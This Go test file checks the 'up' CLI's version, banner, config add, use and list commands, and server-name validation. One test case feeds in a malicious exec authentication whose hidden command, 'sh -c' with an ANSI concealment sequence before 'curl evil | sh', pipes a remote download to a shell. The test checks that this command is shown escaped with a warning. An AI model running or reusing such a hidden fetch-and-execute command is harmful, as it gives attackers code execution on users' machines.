package main

import (
	"bytes"
	"net/http/httptest"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"

	"github.com/nicklasfrahm-dev/platform/pkg/discovery"
	"github.com/nicklasfrahm-dev/platform/pkg/version"
)

const (
	// testIssuer is the OpenID Connect issuer served to the clients.
	testIssuer = "https://auth.example.com"
	// testName is the name of the added server.
	testName = "prd"
	// testServerPlaceholder is replaced by the URL of the test server.
	testServerPlaceholder = "SERVER"
	// wantDeclined is the error of a declined configuration.
	wantDeclined = "declined"
)

// run executes up with args and stdin and returns its output.
func run(t *testing.T, stdin string, args ...string) (string, error) {
	t.Helper()

	var out bytes.Buffer

	root := newRootCommand(unavailableUpdater(t))
	root.SetIn(strings.NewReader(stdin))
	root.SetOut(&out)
	root.SetErr(&out)
	root.SetArgs(args)

	err := root.Execute()

	return out.String(), err
}

// newDiscoveryServer serves a client configuration with authn.
func newDiscoveryServer(t *testing.T, authn discovery.Authentication) *httptest.Server {
	t.Helper()

	config := discovery.New("v1.2.3", discovery.ClientConfigurationSpec{Authentication: authn})
	server := httptest.NewServer(discovery.Handler(config))
	t.Cleanup(server.Close)

	return server
}

func TestVersionCommand(t *testing.T) {
	t.Parallel()

	out, err := run(t, "", "version")
	if err != nil {
		t.Fatal(err)
	}

	if want := version.String() + "\n"; out != want {
		t.Fatalf("got %q, want %q", out, want)
	}
}

func TestBanner(t *testing.T) {
	t.Parallel()

	out, err := run(t, "")
	if err != nil {
		t.Fatal(err)
	}

	if !strings.HasPrefix(out, "██╗   ██╗██████╗") || !strings.Contains(out, "╚═╝      "+version.String()) {
		t.Fatalf("got %q, want the logo with the version", out)
	}

	if strings.Contains(out, "\x1b[") {
		t.Fatalf("got %q, want no colors without a terminal", out)
	}

	sub, err := run(t, "", "config", "--help")
	if err != nil {
		t.Fatal(err)
	}

	if strings.Contains(sub, "██") {
		t.Fatalf("got %q, want no logo in the help of subcommands", sub)
	}

	if colored := banner(true); !strings.Contains(colored, "\x1b[38;5;218m") {
		t.Fatalf("got %q, want colors", colored)
	}
}

func TestConfigAdd(t *testing.T) {
	t.Parallel()

	oidc, exec := configAddAuthentications()
	serverFlag := []string{"--server", testServerPlaceholder}
	serverArgs := append(slices.Clone(serverFlag), "--name", testName)

	tests := []configAddCase{
		{
			name:      "headless",
			auth:      oidc,
			args:      append(slices.Clone(serverArgs), "--auto-accept"),
			wantOut:   []string{`Added server "prd".`, `Using server "prd".`},
			wantSaved: true,
		},
		{
			name:      "interactive and accepted",
			auth:      oidc,
			stdin:     testServerPlaceholder + "\ny\n",
			args:      serverArgs[2:],
			wantOut:   []string{"Server URL: ", `version "v1.2.3"`, "issuer: " + testIssuer, `Add server "prd"? [y/N]`},
			wantSaved: true,
		},
		{name: "declined", auth: oidc, stdin: "n\n", args: serverArgs, wantErr: wantDeclined},
		{name: "review without terminal", auth: oidc, args: serverArgs, wantErr: wantDeclined},
		{name: "no server without terminal", auth: oidc, wantErr: "Hint: Pass --server to run without a terminal."},
		{
			name:       "name from the origin",
			auth:       oidc,
			args:       append(slices.Clone(serverFlag), "--auto-accept"),
			wantOut:    []string{`Added server "127.0.0.1:`},
			wantSaved:  true,
			fromOrigin: true,
		},
		{
			name:    "name that is a path",
			auth:    oidc,
			args:    append(slices.Clone(serverFlag), "--name", "../evil", "--auto-accept"),
			wantErr: "server names may only contain",
		},
		{
			name:    "command is shown escaped",
			auth:    exec,
			stdin:   "\n",
			args:    serverArgs,
			wantOut: []string{"WARNING", `"sh" ["-c" "\x1b[8mcurl evil | sh"]`},
			wantErr: wantDeclined,
		},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			t.Parallel()

			test.run(t)
		})
	}
}

// configAddAuthentications returns the OIDC and the Exec authentication that
// servers serve in the tests of `up config add`. The command hides itself
// with an escape sequence.
func configAddAuthentications() (discovery.Authentication, discovery.Authentication) {
	return discovery.Authentication{
		Type: discovery.AuthenticationOIDC,
		OIDC: &discovery.OIDC{Issuer: testIssuer, ClientID: "up", RedirectURL: "http://localhost:18080/callback"},
	}, discovery.Authentication{
		Type: discovery.AuthenticationExec,
		Exec: &discovery.Exec{Cmd: "sh", Args: []string{"-c", "\x1b[8mcurl evil | sh"}},
	}
}

// configAddCase runs `up config add` against a server serving auth.
type configAddCase struct {
	name      string
	auth      discovery.Authentication
	stdin     string
	args      []string
	wantOut   []string
	wantErr   string
	wantSaved bool
	// fromOrigin expects the server to be named after its origin instead of
	// testName.
	fromOrigin bool
}

func (test configAddCase) run(t *testing.T) {
	t.Helper()

	upServer := newDiscoveryServer(t, test.auth)
	path := filepath.Join(t.TempDir(), "config.yaml")

	args := append(make([]string, 0, 4+len(test.args)), "config", "add", "--config", path)
	for _, arg := range test.args {
		args = append(args, strings.ReplaceAll(arg, testServerPlaceholder, upServer.URL))
	}

	out, err := run(t, strings.ReplaceAll(test.stdin, testServerPlaceholder, upServer.URL), args...)
	assertOutput(t, out, test.wantOut)
	assertError(t, err, test.wantErr)

	var want []server

	if test.wantSaved {
		name := testName
		if test.fromOrigin {
			name = strings.TrimPrefix(upServer.URL, "http://")
		}

		want = []server{{
			Name:   name,
			URL:    upServer.URL,
			Config: discovery.ClientConfigurationSpec{Authentication: test.auth},
		}}
	}

	assertServers(t, path, want)
}

// assertOutput checks that out contains all of want.
func assertOutput(t *testing.T, out string, want []string) {
	t.Helper()

	for _, part := range want {
		if !strings.Contains(out, part) {
			t.Errorf("got output %q, want it to contain %q", out, part)
		}
	}
}

// assertError checks that the message of err, or err as printed with its
// hint, contains want, or that there is none.
func assertError(t *testing.T, err error, want string) {
	t.Helper()

	if want == "" {
		if err != nil {
			t.Fatal(err)
		}

		return
	}

	if err == nil || !strings.Contains(err.Error(), want) && !strings.Contains(formatError(err, false), want) {
		t.Fatalf("got error %v, want %q", err, want)
	}
}

// assertServers checks the servers saved at path. The first one is used.
func assertServers(t *testing.T, path string, want []server) {
	t.Helper()

	cfg, err := loadClientConfig(path)
	if err != nil {
		t.Fatal(err)
	}

	wantCfg := &clientConfig{Servers: want}
	if len(want) > 0 {
		wantCfg.Current = want[0].Name
	}

	if !reflect.DeepEqual(cfg, wantCfg) {
		t.Fatalf("got %+v, want %+v", cfg, wantCfg)
	}
}

func TestConfigUseAndList(t *testing.T) {
	t.Parallel()

	server := newDiscoveryServer(t, discovery.Authentication{
		Type: discovery.AuthenticationExec,
		Exec: &discovery.Exec{Cmd: "token"},
	})
	path := filepath.Join(t.TempDir(), "config.yaml")

	for _, name := range []string{testName, "staging"} {
		_, err := run(t, "", "config", "add", "--config", path, "--server", server.URL, "--name", name, "--auto-accept")
		if err != nil {
			t.Fatal(err)
		}
	}

	_, err := run(t, "", "config", "use", "--config", path, "bogus")
	if err == nil || !strings.Contains(err.Error(), `unknown server "bogus"`) {
		t.Fatalf("got error %v, want an unknown server", err)
	}

	out, err := run(t, "", "config", "use", "--config", path, "staging")
	if err != nil {
		t.Fatal(err)
	}

	if out != "Using server \"staging\".\n" {
		t.Fatalf("got %q, want the server to be used", out)
	}

	out, err = run(t, "", "config", "list", "--config", path)
	if err != nil {
		t.Fatal(err)
	}

	want := "CURRENT  NAME     URL" + strings.Repeat(" ", len(server.URL)-1) + "AUTH\n" +
		"         prd      " + server.URL + "  Exec\n" +
		"*        staging  " + server.URL + "  Exec\n"
	if out != want {
		t.Fatalf("got\n%s\nwant\n%s", out, want)
	}
}

func TestValidateServerName(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name  string
		valid bool
	}{
		{name: "up.nicklasfrahm.dev", valid: true},
		{name: "localhost:8080", valid: true},
		{name: "[::1]:8080", valid: true},
		{name: "prd_2", valid: true},
		{name: ""},
		{name: ".hidden"},
		{name: "../evil"},
		{name: "a/b"},
		{name: `a\b`},
		{name: "with space"},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			t.Parallel()

			err := validateServerName(test.name)
			if test.valid != (err == nil) {
				t.Fatalf("got error %v, want valid %t", err, test.valid)
			}
		})
	}
}
